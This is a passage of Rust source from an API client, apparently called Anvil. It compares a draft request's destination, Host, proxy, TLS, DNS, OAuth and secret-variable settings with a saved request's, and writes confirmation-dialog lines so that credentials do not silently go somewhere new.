                    Protocol::WebSocket => spec.websocket.as_ref().is_some_and(|w| w.bootstrap != WsBootstrap::Http1Upgrade),
                    // Raw TCP and UDP send no headers.
                    Protocol::Tcp | Protocol::Udp => true,
                },
            },
            masque,
            transport: [spec.grpc.as_ref().map(|g| g.plaintext), spec.tcp.as_ref().map(|t| t.tls), spec.udp.as_ref().map(|u| u.dtls)],
            auth,
            oauth_endpoints,
            settings,
            proxy: proxy_profile.map(ProxyBinding::of),
            tls: tls_profile.map(TlsBinding::of),
            proxy_tls: proxy_tls_profile.map(TlsBinding::of),
            datagram_auth,
            secret_vars: secret_vars_of(ctx),
            masked_origin,
            masked_authority,
            masked_masque,
            masked_oauth,
            dynamic_vars,
        }
    }

    fn oauth_endpoints_known(&self) -> bool {
        self.oauth_endpoints.iter().all(|(t, a)| t.is_some() && a.is_some())
    }

    fn same_resolved_parts(&self, other: &Binding) -> bool {
        self.origin == other.origin
            && self.authority == other.authority
            && self.masque == other.masque
            && self.transport == other.transport
            && self.auth == other.auth
            && self.oauth_endpoints == other.oauth_endpoints
            && self.settings == other.settings
            && self.proxy == other.proxy
            && self.tls == other.tls
            && self.proxy_tls == other.proxy_tls
            && self.datagram_auth == other.datagram_auth
    }

    /// Whether `self` uses what it carries as `saved` does. A part that
    /// cannot be worked out before sending matches nothing.
    pub(crate) fn matches(&self, saved: &Binding) -> bool {
        self.origin.is_some()
            && self.authority.is_some()
            && self.masque.is_some()
            && self.oauth_endpoints_known()
            && self.same_resolved_parts(saved)
            && secret_vars_subset(&self.secret_vars, &saved.secret_vars)
    }

    /// The parts [`Binding::matches_under_scope_mutation`] requires to be
    /// equal that can be hashed: two bindings that match have the same key,
    /// so a caller comparing many bindings compares only those that share it.
    pub(crate) fn match_key(&self) -> MatchKey {
        (
            self.origin.clone(),
            self.authority.clone(),
            self.masked_origin.clone(),
            self.masked_authority.clone(),
            self.transport,
            self.auth.0,
        )
    }

    /// Whether its origin, Host authority, MASQUE route and OAuth endpoints
    /// are each known before sending.
    pub(crate) fn destination_known(&self) -> bool {
        self.origin.is_some() && self.authority.is_some() && self.masque.is_some() && self.oauth_endpoints_known()
    }

    /// Whether `self` and `other` address what they carry alike: the same
    /// origin, Host authority, MASQUE route and OAuth endpoints, known or
    /// not, and the same masked target.
    pub(crate) fn same_destination(&self, other: &Binding) -> bool {
        self.origin == other.origin
            && self.authority == other.authority
            && self.masque == other.masque
            && self.oauth_endpoints == other.oauth_endpoints
            && self.masked_origin == other.masked_origin
            && self.masked_authority == other.masked_authority
            && self.masked_masque == other.masked_masque
            && self.masked_oauth == other.masked_oauth
    }

    /// Whether `self` is known to address what it carries where `before` did
    /// ([`Binding::destination_known`] and [`Binding::same_destination`]).
    /// Connection settings (timeouts, TLS, proxy, DNS, auth) may still
    /// differ; a destination not known before sending never counts as kept.
    pub(crate) fn keeps_destination_of(&self, before: &Binding) -> bool {
        self.destination_known() && self.same_destination(before)
    }

    /// Whether a scope or profile mutation (workspace, folder, environment,
    /// TLS profile, proxy profile or app defaults) left an already-saved
    /// request's binding unchanged. Unlike [`Binding::matches`], an unrelated
    /// edit does not falsely mismatch a pre-existing blank or dynamic request,
    /// while any change reaching its masked target, touched dynamic variables,
    /// auth, settings, profiles or secret variables still fails to match.
    pub(crate) fn matches_under_scope_mutation(&self, before: &Binding) -> bool {
        self.same_resolved_parts(before)
            && self.masked_origin == before.masked_origin
            && self.masked_authority == before.masked_authority
            && self.masked_masque == before.masked_masque
            && self.masked_oauth == before.masked_oauth
            && self.dynamic_vars == before.dynamic_vars
            && secret_vars_subset(&self.secret_vars, &before.secret_vars)
    }
}

/// The parts of a context a dialog names, in words the backend works out.
/// A name the webview chose goes through [`shown`]; `None` is "none".
pub(crate) struct Facts {
    pub(crate) destination: String,
    /// The secret variables in scope, by name.
    secret_vars: Vec<String>,
    masque: String,
    dns: Option<String>,
    /// The part of [`Facts::dns`] for the hosts the request resolves to
    /// connect ([`resolved_overrides`]), on its own: [`changes`] names it
    /// when those hosts change though the overrides do not.
    resolved_dns: Option<String>,
    proxy: Option<String>,
    tls: Option<String>,
    /// The TLS profile of the proxy, if it has one.
    proxy_tls: Option<String>,
    auth: String,
    /// The gateway diagnostic lookup a response can start ([`lookup_line`]).
    pub(crate) lookup: Option<String>,
    /// The connection setting past the limit a dialog shows that it would
    /// name ([`unshowable`]), in words; `None` when there is none.
    pub(crate) unshowable: Option<String>,
}

impl Facts {
    pub(crate) fn of(ctx: &ExecutionContext) -> Facts {
        let settings = anvil_engine::settings::resolve(&ctx.settings_layers);
        let proxy = settings.proxy_profile_id.and_then(|id| ctx.proxy_profiles.iter().find(|p| p.id == id));
        let tls = settings.tls_profile_id.and_then(|id| ctx.tls_profiles.iter().find(|p| p.id == id));
        let proxy_tls = proxy.and_then(|p| p.tls_profile_id).and_then(|id| ctx.tls_profiles.iter().find(|t| t.id == id));
        let hosts = lookup_hosts(ctx);
        let resolved = resolved_hosts(ctx, proxy);
        let resolved_dns = resolved_overrides(&settings.dns_overrides, &resolved);
        Facts {
            destination: destination(ctx),
            secret_vars: secret_var_names(ctx),
            masque: masque_proxy(ctx),
            dns: dns_overrides(&settings, &hosts, &resolved),
            resolved_dns: (!resolved_dns.is_empty()).then(|| resolved_dns.join("; ")),
            proxy: proxy.map(proxy_fact),
            tls: tls.map(tls_fact),
            proxy_tls: proxy_tls.map(tls_fact),
            auth: auth_label(&ctx.effective_auth().1),
            lookup: lookup_line(ctx).map(|line| lookup_route(line, &settings, &hosts, tls)),
            unshowable: unshowable(&settings, proxy, [tls, proxy_tls]),
        }
    }
}

/// The hosts that matter to a gateway lookup `ctx` can start ([`lookup_line`]):
/// the admin host and the frontend hosts of every gateway profile with such
/// a lookup. Empty when it can start none.
fn lookup_hosts(ctx: &ExecutionContext) -> Vec<String> {
    if lookup_destination(ctx, Credential::VaultOrTemplate).is_none() {
        return Vec::new();
    }
    let mut hosts = Vec::new();
    for i in &ctx.integrations {
        let anvil_domain::integration::IntegrationKind::FerrumGateway { hosts: frontends, detail, .. } = &i.kind;
        let Some(access) = detail.as_ref().filter(|access| Credential::VaultOrTemplate.counts(access)) else {
            continue;
        };
        if let Ok(admin) = parse_target(&access.base_url, &["https", "http"], &mut Vec::new()) {
            hosts.push(admin.host);
        }
        hosts.extend(frontends.iter().map(|h| h.host.clone()));
    }
    hosts
}

/// Whether the DNS override `d` is for one of `hosts`, matched as the engine
/// matches a gateway profile's hosts (`*.suffix` for any name under it).
fn overrides_one_of(d: &anvil_domain::settings::DnsOverride, hosts: &[String]) -> bool {
    hosts.iter().any(|h| anvil_engine::http_exec::host_matches(h, &d.host))
}

/// The lookup `line` with what of the request's connection settings the
/// lookup may use: its DNS overrides for the lookup's hosts, named whole, and
/// whether its TLS profile adds trust roots (the lookup then trusts them, and
/// resolves the admin host with the system resolver, without a proxy).
fn lookup_route(mut line: String, settings: &EffectiveSettings, hosts: &[String], tls: Option<&TlsProfile>) -> String {
    let dns: Vec<String> = settings.dns_overrides.iter().filter(|d| overrides_one_of(d, hosts)).map(override_fact).collect();
    if !dns.is_empty() {
        line.push_str(&format!("; this request's DNS overrides for the gateway's hosts: {}", dns.join("; ")));
    }
    if let Some(p) = tls.filter(|p| !p.extra_roots_pem.is_empty()) {
        line.push_str(&format!(
            "; its TLS profile “{}” adds trusted root certificates, which the lookup trusts too (it then resolves the admin host with the system resolver and uses no proxy)",
            shown(&p.name)
        ));
    }
    line
}

/// The destination origin of `ctx` as a dialog names it; never one a secret
/// value reaches.
fn destination(ctx: &ExecutionContext) -> String {
    if has_no_url(&ctx.spec.url) {
        return NO_URL.into();
    }
    let r = fixed_resolver(ctx);
    let Some(target) = url_target(ctx, &r) else {
        return format!("{UNKNOWN} (it changes from one send to the next, or does not resolve)");
    };
    unless_secret(&r, origin_of(&target))
}

/// A host a request resolves to connect, with what it is to the request.
type ResolvedHost = (String, &'static str);

/// The hosts `ctx` resolves through its DNS settings to connect, each with
/// what it is to the request: its URL's host (which a request through
/// `proxy` resolves itself when the proxy's exceptions take it), the host
/// of `proxy` (which a proxied request resolves instead), its MASQUE
/// proxy's and its OAuth endpoints'. Each only when known before sending,
/// not an IP address (which no DNS override applies to) and not built from
/// a secret value. A DNS override for any of them is named first and whole
/// ([`dns_overrides`]).
fn resolved_hosts(ctx: &ExecutionContext, proxy: Option<&ProxyProfile>) -> Vec<ResolvedHost> {
    let mut out = Vec::new();
    if !has_no_url(&ctx.spec.url) {
        out.extend(named_host(ctx, |r| url_target(ctx, r)).map(|host| (host, "this request's host")));
    }
    if let Some(p) = proxy
        && let Ok((host, _)) = anvil_transport::net::parse_proxy_address(&p.address)
        && host.parse::<std::net::IpAddr>().is_err()
    {
        out.push((host, "the proxy's host"));
    }
    let masque = ctx.spec.udp.as_ref().and_then(|u| u.masque.as_ref()).filter(|_| ctx.spec.protocol == Protocol::Udp);
    if let Some(m) = masque {
        let target = |r: &Resolver| fixed_target(r, &m.proxy_url, "udp.masque.proxy_url", &["https", "http"]);
        out.extend(named_host(ctx, target).map(|host| (host, "the MASQUE proxy's host")));
    }
    let mut urls = Vec::new();
    oauth_urls(&ctx.effective_auth().1, &mut urls);
    for (url, field) in &urls {
        let target = |r: &Resolver| fixed_target(r, url, field, &["https", "http"]);
        out.extend(named_host(ctx, target).map(|host| (host, "an OAuth endpoint's host")));
    }
    out
}

/// The host of the target `target` works out with a resolver of its own
/// for `ctx`, unless it is an IP address or a secret value reaches it.
fn named_host(ctx: &ExecutionContext, target: impl FnOnce(&Resolver) -> Option<Target>) -> Option<String> {
    let r = fixed_resolver(ctx);
    let host = target(&r)?.host;
    let lower = host.to_ascii_lowercase();
    let secret = r.used_secrets.lock().iter().any(|s| !s.is_empty() && lower.contains(&s.to_ascii_lowercase()));
    (!secret && host.parse::<std::net::IpAddr>().is_err()).then_some(host)
}

/// The OAuth token and authorization endpoint URLs `auth` sets, each with
/// its field.
fn oauth_urls(auth: &AuthConfig, out: &mut Vec<(String, &'static str)>) {
    match auth {
        AuthConfig::OAuth2 { config } => {
            for (url, field) in [(&config.token_url, "auth.token_url"), (&config.authorization_url, "auth.authorization_url")] {
                if !url.trim().is_empty() {
                    out.push((url.clone(), field));
                }
            }
        }
        AuthConfig::Multi { profiles } => {
            for p in profiles {
                oauth_urls(p, out);
            }
        }
        _ => {}
    }
}

/// Whether `url` is blank, or the scheme-only placeholder a new request
/// starts with: neither names a destination.
pub(crate) fn has_no_url(url: &str) -> bool {
    let url = url.trim();
    url.is_empty() || url.eq_ignore_ascii_case("https://")
}

/// The names of the secret variables in scope of `ctx`, each once.
fn secret_var_names(ctx: &ExecutionContext) -> Vec<String> {
    let names: std::collections::BTreeSet<&str> =
        ctx.var_layers.iter().flat_map(|l| l.vars.iter()).filter(|v| v.secret).map(|v| v.name.as_str()).collect();
    names.into_iter().map(String::from).collect()
}

/// The MASQUE proxy origin of `ctx` as a dialog names it; never one a
/// secret value reaches.
fn masque_proxy(ctx: &ExecutionContext) -> String {
    let r = fixed_resolver(ctx);
    match masque_route(ctx, &r) {
        None => UNKNOWN.into(),
        Some(None) => "none".into(),
        Some(Some((origin, _))) => unless_secret(&r, origin),
    }
}

/// `origin`, unless a secret value `r` substituted reaches it.
fn unless_secret(r: &Resolver, origin: String) -> String {
    if r.used_secrets.lock().iter().any(|s| !s.is_empty() && origin.contains(&s.to_ascii_lowercase())) {
        return "an address built from a secret value".into();
    }
    origin
}

fn proxy_kind(kind: ProxyKind) -> &'static str {
    match kind {
        ProxyKind::Http => "HTTP",
        ProxyKind::Https => "HTTPS",
        ProxyKind::Socks5 => "SOCKS5",
        ProxyKind::Hbone => "HBONE",
    }
}

/// A short, non-secret id suffix that tells two identically named profiles
/// apart in the dialog. It uses the random tail of the UUID (not the v7
/// timestamp head), so profiles made in the same millisecond still differ.
fn short_id(id: Id) -> String {
    let hex: String = id.to_string().chars().filter(char::is_ascii_hexdigit).collect();
    hex.chars().skip(hex.len().saturating_sub(8)).collect()
}

/// The longest host name DNS resolves (RFC 1035).
const MAX_HOST_CHARS: usize = 253;
/// The longest IP address, with a port, that a DNS override or a custom
/// resolver can use: `[`, an IPv6 address (45), `%`, a zone index (10),
/// `]:` and a port (5).
const MAX_ADDRESS_CHARS: usize = 64;
/// The longest proxy address that can work: `[`, a host name, `]:` and a
/// port.
const MAX_PROXY_ADDRESS_CHARS: usize = MAX_HOST_CHARS + 8;
/// The most addresses one DNS override, or servers one custom resolver,
/// a dialog names.
const MAX_ADDRESSES: usize = 16;
/// How a dialog names a value past these bounds, on the side it does not
/// confirm (a saved request's, or what a change replaces).
const TOO_LONG: &str = "too long to show";

fn too_long(text: &str, max: usize) -> bool {
    text.chars().count() > max
}

/// Whether the DNS override `d` is past the limit a dialog shows: a host
/// past [`MAX_HOST_CHARS`], more than [`MAX_ADDRESSES`] addresses or an
/// address past [`MAX_ADDRESS_CHARS`].
fn override_too_long(d: &anvil_domain::settings::DnsOverride) -> bool {
    too_long(&d.host, MAX_HOST_CHARS) || d.addresses.len() > MAX_ADDRESSES || d.addresses.iter().any(|a| too_long(a, MAX_ADDRESS_CHARS))
}

/// Whether the custom resolver servers `servers` are more or longer than a
/// dialog shows.
fn servers_too_long(servers: &[String]) -> bool {
    servers.len() > MAX_ADDRESSES || servers.iter().any(|s| too_long(s, MAX_ADDRESS_CHARS))
}

fn proxy_too_long(p: &ProxyProfile) -> bool {
    too_long(&p.address, MAX_PROXY_ADDRESS_CHARS)
}

fn sni_too_long(p: &TlsProfile) -> bool {
    p.server_name_override.as_deref().is_some_and(|name| too_long(name.trim(), MAX_HOST_CHARS))
}

/// The connection setting of `settings`, `proxy` or the TLS profiles `tls`
/// that a dialog names whole and that is past the limit it shows, in words;
/// `None` when there is none. A confirmation that would name such a value
/// is refused instead ([`unshowable_refusal`]), so no line of it is cut
/// short or grows without bound.
fn unshowable(settings: &EffectiveSettings, proxy: Option<&ProxyProfile>, tls: [Option<&TlsProfile>; 2]) -> Option<String> {
    if let Some(d) = settings.dns_overrides.iter().find(|d| override_too_long(d)) {
        return Some(format!("the DNS override for “{}”", shown(&d.host)));
    }
    if matches!(&settings.resolver, ResolverMode::Custom { nameservers } if servers_too_long(nameservers)) {
        return Some("the servers of the custom DNS resolver".into());
    }
    if let Some(p) = proxy.filter(|p| proxy_too_long(p)) {
        return Some(format!("the address of the proxy “{}”", shown(&p.name)));
    }
    if let Some(p) = tls.into_iter().flatten().find(|p| sni_too_long(p)) {
        return Some(format!("the server name (SNI) override of the TLS profile “{}”", shown(&p.name)));
    }
    None
}

/// The refusal of a confirmation that would name `what`
/// ([`Facts::unshowable`]): `subject` names what is refused, `outcome`
/// what came of it.
pub(crate) fn unshowable_refusal(subject: &str, what: &str, outcome: &str) -> String {
    format!(
        "{subject} would use credentials or secret values with a connection setting past the limit the confirmation shows, {what}; {outcome}. The confirmation shows a host name of at most {MAX_HOST_CHARS} characters, an IP address with its port of at most {MAX_ADDRESS_CHARS}, a proxy address of at most {MAX_PROXY_ADDRESS_CHARS}, and at most {MAX_ADDRESSES} addresses for a DNS override or servers for a custom resolver."
    )
}

/// The proxy profile `p` as a dialog names it. The id suffix distinguishes
/// profiles that share a name. The address is named whole: cut short, a
/// long host name could read as a trusted one.
fn proxy_fact(p: &ProxyProfile) -> String {
    let address = if proxy_too_long(p) { format!("with an address {TOO_LONG}") } else { shown_whole(&p.address) };
    format!("“{}” #{} ({} proxy {address})", shown(&p.name), short_id(p.id), proxy_kind(p.kind))
}

/// The DNS resolver of `mode` as a dialog names it, its servers whole.
fn resolver_fact(mode: &ResolverMode) -> String {
    match mode {
        ResolverMode::System => "the system resolver".into(),
        ResolverMode::Custom { nameservers } if servers_too_long(nameservers) => format!("DNS servers {TOO_LONG}"),
        ResolverMode::Custom { nameservers } => format!("the DNS servers {}", shown_whole(&nameservers.join(", "))),
    }
}

/// The DNS override `d` as a dialog names it, whole.
fn override_fact(d: &anvil_domain::settings::DnsOverride) -> String {
    if override_too_long(d) {
        return format!("an override {TOO_LONG}");
    }
    format!("{} → {}", shown_whole(&d.host), shown_whole(&d.addresses.join(", ")))
}

/// The TLS profile `p` as a dialog names it. The id suffix distinguishes
/// profiles that share a name. A server name (SNI) override is named whole:
/// the handshake then asks for that server's certificate, not the URL
/// host's.
fn tls_fact(p: &TlsProfile) -> String {
    let sni = match p.server_name_override.as_deref().map(str::trim).filter(|n| !n.is_empty()) {
        Some(_) if sni_too_long(p) => format!(", server name (SNI) override {TOO_LONG}"),
        Some(name) => format!(", server name (SNI) override “{}”", shown_whole(name)),
        None => String::new(),
    };
    let off = if p.verify { "" } else { ", certificate verification off" };
    let roots = if p.extra_roots_pem.is_empty() { "" } else { ", adds trusted root certificates" };
    format!("“{}” #{}{}{}{}", shown(&p.name), short_id(p.id), sni, off, roots)
}

/// The DNS overrides of `settings`, each named whole: first those for a
/// host in `resolved`, which the request resolves to connect
/// ([`resolved_hosts`]), with what each host is to it, then each one for a
/// host in `hosts` (those of a gateway lookup the request can start, see
/// [`lookup_hosts`]), and of the others at most the first three.
fn dns_overrides(settings: &EffectiveSettings, hosts: &[String], resolved: &[ResolvedHost]) -> Option<String> {
    let all = &settings.dns_overrides;
    if all.is_empty() {
        return None;
    }
    let mut named = resolved_overrides(all, resolved);
    let mut listed = 0;
    let mut more = 0;
    for d in all.iter().filter(|&d| roles_of(d, resolved).is_empty()) {
        if overrides_one_of(d, hosts) {
            named.push(format!("{} (a gateway lookup host)", override_fact(d)));
        } else if listed < 3 {
            listed += 1;
            named.push(override_fact(d));
        } else {
            more += 1;
        }
    }
    if more > 0 {
        named.push(format!("and {more} more"));
    }
    Some(named.join("; "))
}

/// What the host of the DNS override `d` is to the request, by the hosts
/// `resolved` it resolves to connect, each once; empty when it is none of
/// them.
fn roles_of(d: &anvil_domain::settings::DnsOverride, resolved: &[ResolvedHost]) -> Vec<&'static str> {
    let mut roles = Vec::new();
    for (host, role) in resolved {
        if d.host.eq_ignore_ascii_case(host) && !roles.contains(role) {
            roles.push(*role);
        }
    }
    roles
}

/// Each DNS override of `all` for a host in `resolved`, named whole with
/// what that host is to the request, in list order.
fn resolved_overrides(all: &[anvil_domain::settings::DnsOverride], resolved: &[ResolvedHost]) -> Vec<String> {
    let mut named = Vec::new();
    for d in all {
        let roles = roles_of(d, resolved);
        if !roles.is_empty() {
            named.push(format!("{} ({})", override_fact(d), roles.join(" and ")));
        }
    }
    named
}

/// DNS overrides that `draft` sets differently from `saved`, comparing every
/// entry in full. The dialog names at most three besides those for a host
/// the request resolves and a gateway lookup's ([`dns_overrides`]), so a
/// difference can hide past the third.
fn differing_dns_overrides(draft: &EffectiveSettings, saved: &EffectiveSettings) -> usize {
    let n = draft.dns_overrides.len().max(saved.dns_overrides.len());
    (0..n).filter(|&i| draft.dns_overrides.get(i) != saved.dns_overrides.get(i)).count()
}

/// The kind of `auth`, and where an API key goes, in words.
fn auth_label(auth: &AuthConfig) -> String {
    match auth {
        AuthConfig::ApiKey { name, location, .. } => {
            let place = match location {
                KeyLocation::Header => "header",
                KeyLocation::Query => "query parameter",
                KeyLocation::Cookie => "cookie",
            };
            format!("an API key in the {place} “{}”", shown(name))
        }
        AuthConfig::Multi { profiles } => profiles.iter().map(auth_label).collect::<Vec<_>>().join(" and "),
        other => other.kind_label().replace('_', " "),
    }
}

fn said(part: &Option<String>) -> &str {
    part.as_deref().unwrap_or("none")
}

/// The MASQUE proxy origin `b` tunnels through (see [`masque_route`]).
fn masque_origin(b: &Binding) -> Option<Option<&str>> {
    b.masque.as_ref().map(|route| route.as_ref().map(|(origin, _)| origin.as_str()))
}

/// The connection settings of `s` besides its DNS overrides, DNS resolver,
/// proxy, TLS profile and forwarding of credentials on a cross-origin
/// redirect, which a dialog names on their own (the layer a resolver comes
/// from included).
fn others(s: &EffectiveSettings) -> EffectiveSettings {
    let mut rest = EffectiveSettings {
        dns_overrides: Vec::new(),
        resolver: ResolverMode::System,
        proxy_profile_id: None,
        tls_profile_id: None,
        ..s.clone()
    };
    rest.redirects.forward_credentials_cross_origin = false;
    rest.sources.retain(|source| source.field != "resolver");
    rest
}

/// Whether `s` forwards credentials when a redirect leads to another origin.
fn forwards_cross_origin(s: &EffectiveSettings) -> bool {
    s.redirects.forward_credentials_cross_origin
}

/// The line for a request that forwards its credentials when a redirect
/// leads to another origin: that origin then receives them.
const FORWARDS_CROSS_ORIGIN: &str =
    "Redirects: credentials are forwarded when a redirect leads to another origin, which then receives them";

/// The lines [`changes`] gives, and whether any of them establishes a
/// difference: when none does, each says only that something cannot be
/// worked out before sending (a destination, MASQUE proxy, authority or
/// OAuth endpoint not known, or [`NOTHING_SHOWN`]), so the comparison asks
/// because it cannot confirm there is none, and a lead must not claim one.
pub(crate) struct Changes {
    pub(crate) lines: Vec<String>,
    pub(crate) differs: bool,
}

/// What `draft` does differently from `saved` with what it carries, one
/// line for each part, the draft's first.
pub(crate) fn changes(draft: &Binding, facts: &Facts, saved: &Binding, saved_facts: &Facts) -> Changes {
    let mut out = Vec::new();
    let mut differs = false;
    if draft.origin.is_none() || draft.origin != saved.origin {
        // Known on both sides (an origin, or no URL at all) and unequal.
        let known = |b: &Binding, f: &Facts| b.origin.clone().map(Some).or_else(|| (f.destination == NO_URL).then_some(None));
        differs |= matches!((known(draft, facts), known(saved, saved_facts)), (Some(d), Some(k)) if d != k);
        out.push(format!("Destination: {} (saved: {})", facts.destination, saved_facts.destination));
    }
    // A draft with no URL goes nowhere: it has no authority to compare.
    if facts.destination != NO_URL {
        for line in authority_change(draft, saved, saved_facts.destination != NO_URL) {
            differs |= line != UNKNOWN_AUTHORITY && line != SAVED_UNKNOWN_AUTHORITY && line != UNKNOWN_LATER_HOST;
            out.push(line);
        }
    }
    if draft.masque.is_none() || draft.masque != saved.masque {
        differs |= draft.masque.is_some() && saved.masque.is_some();
        let (now, was) = (&facts.masque, &saved_facts.masque);
        out.push(if draft.masque.is_some() && masque_origin(draft) == masque_origin(saved) {
            format!("MASQUE proxy: {now}, with another routing template")
        } else {
            format!("MASQUE proxy: {now} (saved: {was})")
        });
    }
    // Every line from here on but an OAuth one that cannot be compared,
    // and the line at `moved_hosts`, names a difference.
    let certain = out.len();
    let mut moved_hosts = None;
    // The shown text also depends on which hosts a gateway lookup uses, so
    // only overrides that differ are named as a difference.
    if draft.settings.dns_overrides != saved.settings.dns_overrides {
        if facts.dns != saved_facts.dns {
            out.push(format!("DNS overrides: {} (saved: {})", said(&facts.dns), said(&saved_facts.dns)));
        } else {
            let n = differing_dns_overrides(&draft.settings, &saved.settings);
            let what = if n == 1 { "override differs" } else { "overrides differ" };
            out.push(format!("DNS overrides: {n} {what} past the shown text"));
        }
    } else if facts.resolved_dns.is_some() && facts.resolved_dns != saved_facts.resolved_dns {
        // The same overrides, but a host the request resolves changed (its
        // URL's, its proxy's, its MASQUE proxy's or an OAuth endpoint's), and
        // an override applies to the new one: name it, though it may have
        // counted only in "and N more" before. Not itself a difference: the
        // line for the host that changed says that, and a host not known
        // before sending on one side moves it too.
        moved_hosts = Some(out.len());
        out.push(format!(
            "DNS overrides for this request's hosts: {} (saved: {})",
            said(&facts.resolved_dns),
            said(&saved_facts.resolved_dns)
        ));
    }
    // Another resolver answers for every host no override covers.
    if draft.settings.resolver != saved.settings.resolver {
        out.push(format!("DNS resolver: {} (saved: {})", resolver_fact(&draft.settings.resolver), resolver_fact(&saved.settings.resolver)));
    }
    if facts.proxy != saved_facts.proxy {
        out.push(format!("Proxy: {} (saved: {})", said(&facts.proxy), said(&saved_facts.proxy)));
    } else if draft.proxy != saved.proxy {
        out.push(format!("Proxy: {} has changed settings", said(&facts.proxy)));
    }
    if facts.tls != saved_facts.tls {
        out.push(format!("TLS profile: {} (saved: {})", said(&facts.tls), said(&saved_facts.tls)));
    } else if draft.tls != saved.tls {
        out.push(format!("TLS profile: {} has changed settings", said(&facts.tls)));
    }
    // The proxy's own TLS profile, named on its own: one profile can be a
    // request's and its proxy's, and one change can reach either.
    if facts.proxy_tls != saved_facts.proxy_tls {
        out.push(format!("Proxy TLS profile: {} (saved: {})", said(&facts.proxy_tls), said(&saved_facts.proxy_tls)));
    } else if draft.proxy_tls != saved.proxy_tls {
        out.push(format!("Proxy TLS profile: {} of the proxy {} has changed settings", said(&facts.proxy_tls), said(&facts.proxy)));
    }
    if draft.transport != saved.transport {
        out.push("TLS: the protocol's own choice of TLS or cleartext differs".into());
    }
    if draft.auth != saved.auth {
        out.push(if facts.auth == saved_facts.auth {
            format!("Auth: {}, with another credential or option, or set elsewhere", facts.auth)
        } else {
            format!("Auth: {} (saved: {})", facts.auth, saved_facts.auth)
        });
    }
    out.extend(oauth_change(draft, saved));
    if draft.datagram_auth != saved.datagram_auth {
        out.push("PROXY protocol authentication differs".into());
    }
    if !secret_vars_subset(&draft.secret_vars, &saved.secret_vars) {
        out.push("Secret variables: different secret variables are in scope".into());
    }
    match (forwards_cross_origin(&draft.settings), forwards_cross_origin(&saved.settings)) {
        (true, false) => out.push(format!("{FORWARDS_CROSS_ORIGIN} (saved: not forwarded)")),
        (false, true) => out.push("Redirects: credentials are no longer forwarded when a redirect leads to another origin".into()),
        _ => {}
    }
    if others(&draft.settings) != others(&saved.settings) {
        out.push("Other connection settings (redirects, timeouts, retries and the like) differ".into());
    }
    differs |= out
        .iter()
        .enumerate()
        .skip(certain)
        .any(|(i, line)| Some(i) != moved_hosts && line != UNKNOWN_OAUTH && line != SAVED_UNKNOWN_OAUTH);
    if out.is_empty() {
        // The comparison is conservative (a value set per send, or a header
        // the protocol does not send, is taken as possibly different), so
        // no difference may be shown: say only what is known.
        out.push(NOTHING_SHOWN.into());
    }
    // Not a difference: what a response to this request can start.
    out.extend(facts.lookup.clone());
    Changes { lines: out, differs }
}

/// The OAuth lines for `draft` against `saved`. Each token and
/// authorization endpoint is compared with the saved request's in its place
/// when both are known, so one that cannot be worked out never hides a
/// known change to another; the endpoints that cannot be compared are then
/// named as such (the draft's first, or else the saved request's). No
/// endpoint is shown.
fn oauth_change(draft: &Binding, saved: &Binding) -> Vec<String> {
    let mut out = Vec::new();
    let slots =
        |b: &Binding| -> Vec<Option<RedactedSecret>> { b.oauth_endpoints.iter().flat_map(|(t, a)| [t.clone(), a.clone()]).collect() };
    let (now, was) = (slots(draft), slots(saved));
    if now.len() != was.len() {
        // A profile added or taken out: no endpoint is compared with
        // another, so none is said to resolve differently.
        out.push(OAUTH_PROFILES_CHANGED.into());
    } else if now.iter().zip(&was).any(|(n, w)| matches!((n, w), (Some(n), Some(w)) if n != w))
        || (draft.oauth_endpoints_known() && saved.oauth_endpoints_known() && draft.masked_oauth != saved.masked_oauth)
    {
        out.push("OAuth endpoint: resolves differently than before".into());
    }
    if !draft.oauth_endpoints_known() {
        out.push(UNKNOWN_OAUTH.into());
    } else if !saved.oauth_endpoints_known() && (draft.oauth_endpoints != saved.oauth_endpoints || draft.masked_oauth != saved.masked_oauth)
    {
        out.push(SAVED_UNKNOWN_OAUTH.into());
    }
    out
}

/// The OAuth line when the draft has more or fewer OAuth profiles than the
/// saved request.
const OAUTH_PROFILES_CHANGED: &str = "OAuth endpoint: these changes add or remove an OAuth profile and its endpoints";

/// The line when no difference can be shown, though the confirmation
/// cannot tell the draft's connection from the saved request's.
pub(crate) const NOTHING_SHOWN: &str =
    "Connection: no difference Anvil can show, but it cannot confirm before sending that it is the saved request's";

/// The line for how `draft` sets the request authority differently from
/// `saved`. A Host header (or an API key that writes one) is compared
/// whenever both sides' are known, so adding, removing or changing one is
/// named even when the authority it gives is unchanged; an authority that
/// follows the URL is covered by the destination line. Neither value is
/// shown: a Host header may hold a secret value. A Host line compares the
/// Host headers themselves, so it appears only when they differ, and says
/// no more than that (`shop.example` and `SHOP.example` name one server,
/// but are not the same text). An authority not known before sending is
/// named as such, without saying what sets it: a header whose name changes
/// per send may or may not be Host. A protocol that sends no headers (raw
/// TCP or UDP) has no Host ([`Binding::of`]), so its authority is the URL's
/// whatever Host it configures. A saved request with no URL
/// (`saved_has_url` false) has no authority to call unknown: the
/// destination line says it has no URL.
fn authority_change(draft: &Binding, saved: &Binding, saved_has_url: bool) -> Vec<String> {
    // Configured later Host fields are compared on their own, whatever is
    // known of the first.
    first_host_change(draft, saved, saved_has_url).into_iter().chain(later_host_change(draft, saved)).collect()
}

/// The line for how `draft` sets the authority itself (its first Host, or
/// the URL's) differently from `saved` (see [`authority_change`]).
fn first_host_change(draft: &Binding, saved: &Binding, saved_has_url: bool) -> Option<String> {
    let url_known = draft.origin.is_some();
    if url_known && draft.source.host.is_none() {
        return Some(UNKNOWN_AUTHORITY.into());
    }
    // When the draft's URL is not known, the destination line says so, but
    // Host headers known on both sides are still compared: the Host may be
    // the change made.
    let drafted = draft.source.host.as_ref()?;
    let Some(kept) = saved.source.host.as_ref() else {
        // The draft's authority is known here (its URL and Host are), the
        // saved one's is not: they cannot be compared.
        return (url_known && saved_has_url).then(|| SAVED_UNKNOWN_AUTHORITY.into());
    };
    match (drafted, kept) {
        (Some(d), Some(k)) if d != k => Some("Host header: differs from the saved request's".into()),
        (Some(_), None) => Some("Host header: set by these changes".into()),
        (None, Some(_)) => Some("Host header: none (the saved request sets one)".into()),
        // The same first Host, or none on either side: any other difference
        // is the URL's, which the destination line shows.
        _ => None,
    }
}

/// The line for configured Host fields after the first that may differ from
/// the saved request's: their values differ in any way (a value, a field
/// added or taken out), or either side has one not known before sending,
/// which may differ from send to send however the two are written. Only the
/// first Host names the authority and is compared. Whether a later one is
/// sent at all is up to the transport (HTTP/2 and HTTP/3 send the
/// authority alone, and some HTTP/1.1 transports, gRPC-Web among them,
/// write one Host from it), and a header whose name changes per send may
/// or may not be one: so the line speaks of the configured fields, says
